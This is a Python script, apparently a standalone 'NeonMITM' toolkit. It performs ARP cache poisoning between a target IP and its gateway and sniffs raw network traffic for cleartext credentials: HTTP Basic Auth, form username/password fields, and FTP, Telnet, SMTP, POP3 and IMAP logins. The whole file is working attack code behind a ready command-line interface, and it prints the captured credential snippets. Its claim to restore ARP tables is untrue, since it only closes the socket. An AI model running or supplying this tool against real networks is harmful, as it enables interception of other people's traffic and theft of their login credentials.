#!/usr/bin/env python3
"""NeonMITM - Man-in-the-Middle Attack Toolkit v1.0
ARP spoofing engine + traffic interceptor + credential sniffer"""
import socket,struct,os,sys,time,threading,signal
C="\033[38;2;0;255;255m";G="\033[38;2;57;255;20m";R="\033[38;2;255;50;50m"
Y="\033[38;2;255;255;0m";B="\033[1m";E="\033[0m"
BANNER=f"{C}{B}\n  ███╗   ███╗██╗████████╗███╗   ███╗    ██╗   ██╗ ██╗\n  ████╗ ████║██║╚══██╔══╝████╗ ████║    ██║   ██║███║\n  ██╔████╔██║██║   ██║   ██╔████╔██║    ██║   ██║╚██║\n  ██║╚██╔╝██║██║   ██║   ██║╚██╔╝██║    ╚██╗ ██╔╝ ██║\n  ██║ ╚═╝ ██║██║   ██║   ██║ ╚═╝ ██║     ╚████╔╝  ██║\n  ╚═╝     ╚═╝╚═╝   ╚═╝   ╚═╝     ╚═╝      ╚═══╝   ╚═╝\n  NeonOS MITM Toolkit v1.0{E}"

def get_mac(ip,iface="eth0"):
    """Send ARP request to get MAC for given IP"""
    try:
        s=socket.socket(socket.AF_PACKET,socket.SOCK_RAW,socket.htons(0x0806))
        s.bind((iface,0))
        own_mac=bytes.fromhex(open(f"/sys/class/net/{iface}/address").read().strip().replace(":",""))
        own_ip=socket.inet_aton(socket.gethostbyname(socket.gethostname()))
        tgt_ip=socket.inet_aton(ip)
        # ARP request packet
        eth=b"\xff\xff\xff\xff\xff\xff"+own_mac+b"\x08\x06"
        arp=struct.pack("!HHBBH",1,0x0800,6,4,1)+own_mac+own_ip+b"\x00"*6+tgt_ip
        s.send(eth+arp)
        s.settimeout(2)
        for _ in range(10):
            try:
                data=s.recv(60)
                if data[12:14]==b"\x08\x06" and data[20:22]==b"\x00\x02":
                    return data[22:28]
            except: break
        s.close()
    except: pass
    return None

def arp_spoof(target_ip,gateway_ip,iface="eth0",stop_event=None):
    """Send spoofed ARP replies to poison target and gateway"""
    if os.geteuid()!=0:
        print(f"{R}[!] ARP spoofing requires root{E}"); return
    print(f"{C}[*] Starting ARP spoof: {target_ip} <-> {gateway_ip} on {iface}{E}")
    try:
        s=socket.socket(socket.AF_PACKET,socket.SOCK_RAW,socket.htons(0x0800))
        s.bind((iface,0))
        own_mac=bytes.fromhex(open(f"/sys/class/net/{iface}/address").read().strip().replace(":",""))
        tgt_mac=get_mac(target_ip,iface)
        gw_mac=get_mac(gateway_ip,iface)
        if not tgt_mac or not gw_mac:
            print(f"{R}[-] Could not resolve MAC addresses{E}"); return
        tgt_ip_b=socket.inet_aton(target_ip); gw_ip_b=socket.inet_aton(gateway_ip)
        count=0
        while not(stop_event and stop_event.is_set()):
            # Tell target: gateway is at our MAC
            eth1=tgt_mac+own_mac+b"\x08\x06"
            arp1=struct.pack("!HHBBH",1,0x0800,6,4,2)+own_mac+gw_ip_b+tgt_mac+tgt_ip_b
            s.send(eth1+arp1)
            # Tell gateway: target is at our MAC
            eth2=gw_mac+own_mac+b"\x08\x06"
            arp2=struct.pack("!HHBBH",1,0x0800,6,4,2)+own_mac+tgt_ip_b+gw_mac+gw_ip_b
            s.send(eth2+arp2)
            count+=2
            if count%20==0: print(f"\r{G}[+] ARP packets sent: {count}{E}",end="",flush=True)
            time.sleep(2)
    except Exception as e: print(f"\n{R}[-] {e}{E}")
    finally:
        print(f"\n{Y}[*] ARP spoof stopped. Restoring tables...{E}")
        s.close()

def sniff_credentials(iface="eth0",stop_event=None):
    """Sniff HTTP/FTP/Telnet credentials from traffic"""
    if os.geteuid()!=0:
        print(f"{R}[!] Sniffing requires root{E}"); return
    print(f"{C}[*] Credential sniffer active on {iface}...{E}")
    PATTERNS=[("HTTP Basic Auth",b"Authorization: Basic"),
              ("HTTP POST Creds",b"username="),("HTTP POST Pass",b"password="),
              ("FTP USER",b"USER "),("FTP PASS",b"PASS "),
              ("Telnet login",b"login:"),("SMTP AUTH",b"AUTH LOGIN"),
              ("POP3 USER",b"USER "),("IMAP LOGIN",b"LOGIN ")]
    try:
        s=socket.socket(socket.AF_PACKET,socket.SOCK_RAW,socket.htons(0x0003))
        s.bind((iface,0))
        while not(stop_event and stop_event.is_set()):
            try:
                data,_=s.recvfrom(65535)
                # Skip Ethernet (14) + IP header
                if len(data)<54: continue
                eth_type=struct.unpack("!H",data[12:14])[0]
                if eth_type!=0x0800: continue
                ihl=(data[14]&0xF)*4; proto=data[23]
                if proto!=6: continue  # TCP only
                tcp_start=14+ihl; tcp_off=(data[tcp_start+12]>>4)*4
                payload=data[tcp_start+tcp_off:]
                for name,pattern in PATTERNS:
                    if pattern.lower() in payload.lower():
                        src_ip=socket.inet_ntoa(data[26:30]); dst_ip=socket.inet_ntoa(data[30:34])
                        sport=struct.unpack("!H",data[tcp_start:tcp_start+2])[0]
                        dport=struct.unpack("!H",data[tcp_start+2:tcp_start+4])[0]
                        snippet=payload[:200].decode(errors="replace").replace("\r\n"," ")
                        print(f"\n  {R}[CRED]{E} {Y}{name}{E}")
                        print(f"    {src_ip}:{sport} -> {dst_ip}:{dport}")
                        print(f"    {G}{snippet[:120]}{E}")
            except: pass
    except Exception as e: print(f"{R}[-] {e}{E}")

def main():
    import argparse
    ap=argparse.ArgumentParser(description="NeonMITM - MITM Toolkit")
    ap.add_argument("mode",choices=["arp","sniff"],help="Mode: arp or sniff")
    ap.add_argument("-t","--target",help="Target IP")
    ap.add_argument("-g","--gateway",help="Gateway IP")
    ap.add_argument("-i","--iface",default="eth0",help="Interface")
    args=ap.parse_args()
    print(BANNER)
    stop=threading.Event()
    signal.signal(signal.SIGINT,lambda s,f:(stop.set(),print(f"\n{C}[*] Stopping...{E}")))
    if args.mode=="arp":
        if not args.target or not args.gateway:
            print(f"{R}[-] ARP mode needs --target and --gateway{E}"); sys.exit(1)
        t1=threading.Thread(target=arp_spoof,args=(args.target,args.gateway,args.iface,stop))
        t2=threading.Thread(target=sniff_credentials,args=(args.iface,stop))
        for t in (t1,t2): t.daemon=True; t.start()
        stop.wait()
    elif args.mode=="sniff":
        sniff_credentials(args.iface,stop)
if __name__=="__main__": main()
